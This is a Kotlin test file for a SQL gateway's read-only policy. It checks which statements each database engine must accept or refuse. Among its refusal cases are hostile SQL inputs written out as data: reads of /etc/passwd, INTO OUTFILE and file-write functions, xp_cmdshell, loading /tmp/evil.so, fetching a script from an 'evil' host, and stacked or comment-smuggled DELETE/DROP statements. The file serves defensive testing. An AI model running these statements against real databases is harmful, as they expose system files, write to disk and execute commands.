package io.github.dromero001.sqlgateway.adapters.sqlparser

import io.github.dromero001.sqlgateway.domain.Engine
import io.github.dromero001.sqlgateway.domain.QueryPolicy
import io.github.dromero001.sqlgateway.domain.Verdict
import io.kotest.assertions.withClue
import io.kotest.matchers.string.shouldContain
import io.kotest.matchers.types.shouldBeInstanceOf
import org.junit.jupiter.params.ParameterizedTest
import org.junit.jupiter.params.provider.Arguments
import org.junit.jupiter.params.provider.MethodSource

/**
 * The table of statements per engine that the first read-only layer must accept or refuse (DESIGN, Quality),
 * through the real parser and the domain's policy. `ALLOWED` means accepted; `REFUSED` means refused for any
 * reason; anything else is a fragment the refusal must contain.
 */
class HostileStatementsTest {
    private val classifier = JSqlParserClassifier()

    @ParameterizedTest(name = "{0}: {1}")
    @MethodSource("statements")
    fun `the classifier and the policy accept or refuse each statement`(
        engine: Engine,
        sql: String,
        expected: String,
    ) {
        val verdict = QueryPolicy.judge(classifier.classify(sql, engine), engine)
        withClue("$engine: $sql -> $verdict") {
            when (expected) {
                ALLOWED -> verdict.shouldBeInstanceOf<Verdict.Allowed>()
                REFUSED -> verdict.shouldBeInstanceOf<Verdict.Refused>()
                else -> verdict.shouldBeInstanceOf<Verdict.Refused>().reason shouldContain expected
            }
        }
    }

    companion object {
        private const val ALLOWED = "ALLOWED"
        private const val REFUSED = "REFUSED"

        /** GLOB is SQLite's alone: elsewhere it is not an operator, and the statement stays unparseable. */
        private val globOutsideSqlite =
            listOf("SELECT * FROM customers WHERE name GLOB 'TEST*'" to "could not be parsed")

        /** Statements every engine must treat the same way. */
        private val common =
            listOf(
                "SELECT 1" to ALLOWED,
                "SELECT * FROM customers WHERE id = ?" to ALLOWED,
                "SELECT * FROM customers;" to ALLOWED,
                "WITH t AS (SELECT 1 AS x) SELECT x FROM t" to ALLOWED,
                "SELECT name FROM customers UNION SELECT name FROM suppliers" to ALLOWED,
                "SELECT c.name, count(*) FROM customers c JOIN accounts a ON a.customer_id = c.id GROUP BY c.name" to
                    ALLOWED,
                "SELECT * FROM customers WHERE id IN (SELECT customer_id FROM accounts)" to ALLOWED,
                "EXPLAIN SELECT * FROM customers" to ALLOWED,
                "SELECT 1 -- ; DROP TABLE customers" to ALLOWED,
                "SELECT '/*!' AS s, 'a;b' AS t" to ALLOWED,
                "SELECT 1; DELETE FROM customers" to "exactly one statement",
                "SELECT 1 /* a comment */; DROP TABLE customers" to "exactly one statement",
                "SELECT 1;; SELECT 2" to REFUSED,
                "DELETE FROM customers" to "DELETE",
                "UPDATE customers SET name = 'x'" to "UPDATE",
                "INSERT INTO customers (id) VALUES (1)" to "INSERT",
                "INSERT INTO archive SELECT * FROM customers" to "INSERT",
                "DROP TABLE customers" to "DROP",
                "CREATE TABLE x (i INT)" to "CREATE",
                "ALTER TABLE customers ADD COLUMN x INT" to "ALTER",
                "TRUNCATE TABLE customers" to "TRUNCATE",
                "GRANT SELECT ON customers TO PUBLIC" to REFUSED,
                "CALL refresh_balances()" to REFUSED,
                "EXPLAIN DELETE FROM customers" to "only queries",
                "SELECT * INTO copy_of_customers FROM customers" to "INTO",
                "SELECT * FROM customers FOR UPDATE" to "lock",
                "SELECT nextval('customer_ids')" to "nextval",
                "this is not sql" to "could not be parsed",
                "" to "could not be parsed",
                "MERGE INTO customers c USING staging s ON c.id = s.id WHEN MATCHED THEN UPDATE SET name = s.name" to
                    REFUSED,
                // `sample` is a keyword of JSqlParser only (for Oracle's SAMPLE clause), a name in every engine here.
                "SELECT substr(name, 1, 3) AS sample FROM customers" to ALLOWED,
                "SELECT name sample FROM customers" to ALLOWED,
                "SELECT sample FROM customers" to ALLOWED,
                "SELECT Sample.id FROM customers AS Sample" to ALLOWED,
                "SELECT id FROM sample WHERE sample.id = ?" to ALLOWED,
                "DELETE FROM sample" to "DELETE",
                "UPDATE customers SET sample = 'x'" to "UPDATE",
                "INSERT INTO sample SELECT * FROM customers" to "INSERT",
                "SELECT 1 AS sample; DELETE FROM customers" to "exactly one statement",
                "SELECT * INTO sample FROM customers" to "INTO",
                "SELECT sample FROM customers FOR UPDATE" to "lock",
                "SELECT nextval('sample')" to "nextval",
            )

        private val perEngine =
            mapOf(
                Engine.POSTGRESQL to
                    listOf(
                        "WITH d AS (DELETE FROM customers RETURNING *) SELECT * FROM d" to "WITH",
                        "WITH u AS (UPDATE customers SET name = 'x' RETURNING *) SELECT * FROM u" to "WITH",
                        "WITH i AS (INSERT INTO customers (id) VALUES (9) RETURNING id) SELECT * FROM i" to "WITH",
                        "WITH sample AS (DELETE FROM customers RETURNING *) SELECT * FROM sample" to "WITH",
                        "SELECT pg_terminate_backend(pid) AS sample FROM pg_stat_activity" to "pg_terminate_backend",
                        "SELECT pg_terminate_backend(123)" to "pg_terminate_backend",
                        "SELECT pg_catalog.set_config('search_path', 'x', false)" to "set_config",
                        "SELECT lo_import('/etc/passwd')" to "lo_import",
                        "SELECT query_to_xml('DELETE FROM customers', true, true, '')" to "query_to_xml",
                        "SELECT * FROM dblink('host=evil', 'SELECT 1') AS t(a int)" to "dblink",
                        "SELECT * FROM customers FOR SHARE" to "lock",
                        "SELECT * FROM customers FOR NO KEY UPDATE" to "lock",
                        "SELECT * FROM customers FOR UPDATE SKIP LOCKED" to "lock",
                        "SELECT setval('customer_ids', 1)" to "setval",
                        "SELECT schema_to_xml('public', true, true, '')" to "schema_to_xml",
                        "SELECT database_to_xml(true, true, '')" to "database_to_xml",
                        "SELECT * FROM ts_stat('SELECT email::tsvector FROM customers')" to "ts_stat",
                        "SELECT dblink_connect_u('host=evil')" to "dblink_connect_u",
                        "SELECT most_common_vals FROM pg_stats" to "pg_stats",
                        "SELECT * FROM pg_catalog.pg_authid" to "pg_authid",
                        "SELECT count(*) OVER (PARTITION BY pg_terminate_backend(1)) FROM customers" to
                            "pg_terminate_backend",
                        "SELECT (ARRAY[1, 2])[pg_terminate_backend(1)::int]" to "pg_terminate_backend",
                        "SELECT string_agg(name, ',' ORDER BY pg_read_file('/x')) FROM customers" to "pg_read_file",
                        "SELECT \"pg_read_file\" ('/x')" to "pg_read_file",
                        "SELECT pg_read_file /* x */ ('/x')" to "pg_read_file",
                        "COPY customers TO STDOUT" to REFUSED,
                        "SET ROLE admin" to REFUSED,
                        "DO $$ BEGIN DELETE FROM customers; END $$" to REFUSED,
                        "SELECT name::text, created_at::date FROM customers" to ALLOWED,
                        """SELECT "Name" FROM "Customers"""" to ALLOWED,
                        "SELECT * FROM generate_series(1, 3)" to ALLOWED,
                        "VALUES (1), (2)" to ALLOWED,
                    ),
                Engine.MYSQL to mysqlFamily(),
                Engine.MARIADB to
                    mysqlFamily() +
                    listOf(
                        "SELECT NEXTVAL(customer_ids)" to "nextval",
                        "SELECT NEXT VALUE FOR customer_ids" to "sequence",
                    ),
                Engine.SQLSERVER to
                    listOf(
                        "SELECT TOP 10 * FROM [dbo].[customers]" to ALLOWED,
                        "SELECT [email] FROM [customers] WITH (NOLOCK)" to ALLOWED,
                        "SELECT * INTO #copy FROM customers" to "INTO",
                        "EXEC xp_cmdshell 'dir'" to REFUSED,
                        "EXECUTE sp_executesql N'DELETE FROM customers'" to REFUSED,
                        "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=evil', 'SELECT 1') AS t" to REFUSED,
                        "SELECT * FROM customers WITH (UPDLOCK)" to REFUSED,
                        "SELECT * FROM customers WITH (TABLOCKX)" to REFUSED,
                        "SELECT NEXT VALUE FOR dbo.customer_ids" to "sequence",
                        "WAITFOR DELAY '00:00:10'" to REFUSED,
                        "SELECT * FROM sys.fn_trace_gettable('c:\\x.trc', 1)" to "fn_trace_gettable",
                        "SELECT * FROM sys.dm_os_file_exists('c:\\x')" to "dm_os_file_exists",
                        "SELECT * FROM sys.fn_xe_file_target_read_file('x', NULL, NULL, NULL)" to
                            "fn_xe_file_target_read_file",
                        "DBCC CHECKDB" to REFUSED,
                        "SELECT [sample] FROM [customers]" to ALLOWED,
                        "SELECT sample FROM customers WITH (UPDLOCK)" to REFUSED,
                    ),
                Engine.SQLITE to
                    listOf(
                        "SELECT load_extension('/tmp/evil.so')" to "load_extension",
                        "SELECT writefile('/tmp/x', 'y')" to "writefile",
                        "ATTACH DATABASE 'other.db' AS other" to REFUSED,
                        "DETACH DATABASE other" to REFUSED,
                        "PRAGMA writable_schema = 1" to REFUSED,
                        "VACUUM INTO '/tmp/copy.db'" to REFUSED,
                        "REPLACE INTO customers (id) VALUES (1)" to REFUSED,
                        "SELECT id, name FROM customers LIMIT 5 OFFSET 2" to ALLOWED,
                        "SELECT writefile('/tmp/x', sample) FROM customers" to "writefile",
                        // GLOB, SQLite's case-sensitive LIKE with wildcards, is not in JSqlParser's grammar.
                        "SELECT * FROM customers WHERE name GLOB 'TEST*'" to ALLOWED,
                        "SELECT count(*) FROM transactions WHERE booked_at NOT GLOB '[0-9]*' OR amount IS NULL" to
                            ALLOWED,
                        "SELECT substr(booked_at, 1, 25) AS sample FROM transactions WHERE booked_at glob ?" to ALLOWED,
                        "SELECT name GLOB 'A*' AS starts_with_a FROM customers" to ALLOWED,
                        "DELETE FROM customers WHERE name GLOB 'TEST*'" to "DELETE",
                        "UPDATE customers SET name = 'x' WHERE name GLOB 'TEST*'" to "UPDATE",
                        "WITH d AS (DELETE FROM customers WHERE name GLOB 'TEST*' RETURNING *) SELECT * FROM d" to
                            "WITH",
                        "SELECT * FROM customers WHERE name GLOB 'a*'; DELETE FROM customers" to
                            "exactly one statement",
                        "SELECT load_extension('/tmp/evil.so') WHERE 'a' GLOB 'a'" to "load_extension",
                        "SELECT * FROM customers WHERE name GLOB 'a*' AND writefile('/tmp/x', iban) > 0" to "writefile",
                        "SELECT * FROM customers WHERE name GLOB 'a*' FOR UPDATE" to "lock",
                    ),
                Engine.H2 to
                    listOf(
                        "SELECT FILE_WRITE('x', '/tmp/x')" to "file_write",
                        "SELECT * FROM CSVREAD('/etc/passwd')" to "csvread",
                        "CALL CSVWRITE('/tmp/x.csv', 'SELECT * FROM customers')" to REFUSED,
                        "SCRIPT TO '/tmp/dump.sql'" to REFUSED,
                        "RUNSCRIPT FROM 'http://evil/x.sql'" to REFUSED,
                        "CREATE ALIAS EVIL AS 'String e(String c) { return c; }'" to REFUSED,
                        "SELECT LINK_SCHEMA('x', '', 'jdbc:h2:mem:', '', '', 'PUBLIC')" to "link_schema",
                        "SELECT NEXT VALUE FOR customer_ids" to "sequence",
                        "SET MODE MySQL" to REFUSED,
                        "SHUTDOWN" to REFUSED,
                        "SELECT FILE_WRITE(sample, '/tmp/x') FROM customers" to "file_write",
                    ),
                Engine.GENERIC to
                    listOf(
                        "SELECT pg_read_file('/etc/passwd')" to "pg_read_file",
                        "SELECT load_file('/etc/passwd')" to "load_file",
                        "SELECT UTL_HTTP.REQUEST('http://evil/') FROM dual" to "utl_http",
                        "SELECT 1 /*!50000 INTO OUTFILE '/tmp/x' */" to "/*!",
                    ),
            )

        private fun mysqlFamily() =
            listOf(
                "SELECT 1 /*!50000 INTO OUTFILE '/tmp/x' */" to "/*!",
                "SELECT 1 /*! ; DROP TABLE customers */" to "/*!",
                "SELECT * FROM customers INTO OUTFILE '/tmp/x'" to REFUSED,
                "SELECT name INTO @v FROM customers" to REFUSED,
                "SELECT GET_LOCK('x', 10)" to "get_lock",
                "SELECT LOAD_FILE('/etc/passwd')" to "load_file",
                "SELECT BENCHMARK(1000000, MD5('x'))" to "benchmark",
                "SELECT * FROM customers LOCK IN SHARE MODE" to REFUSED,
                "SELECT * FROM customers FOR SHARE" to "lock",
                "SELECT 1 --1" to "--",
                "SELECT 1 -- a comment" to ALLOWED,
                "SELECT `id`, `name` FROM `customers` LIMIT 5" to ALLOWED,
                "HANDLER customers OPEN" to REFUSED,
                "LOAD DATA INFILE '/tmp/x' INTO TABLE customers" to REFUSED,
                "SHOW GRANTS" to REFUSED,
                "SELECT sample FROM customers INTO OUTFILE '/tmp/x'" to REFUSED,
                "SELECT 1 AS sample /*!50000 INTO OUTFILE '/tmp/x' */" to "/*!",
            )

        @JvmStatic
        fun statements(): List<Arguments> =
            Engine.entries.flatMap { engine ->
                val glob = if (engine == Engine.SQLITE) emptyList() else globOutsideSqlite
                (common + perEngine[engine].orEmpty() + glob).map { (sql, expected) ->
                    Arguments.of(engine, sql, expected)
                }
            }
    }
}
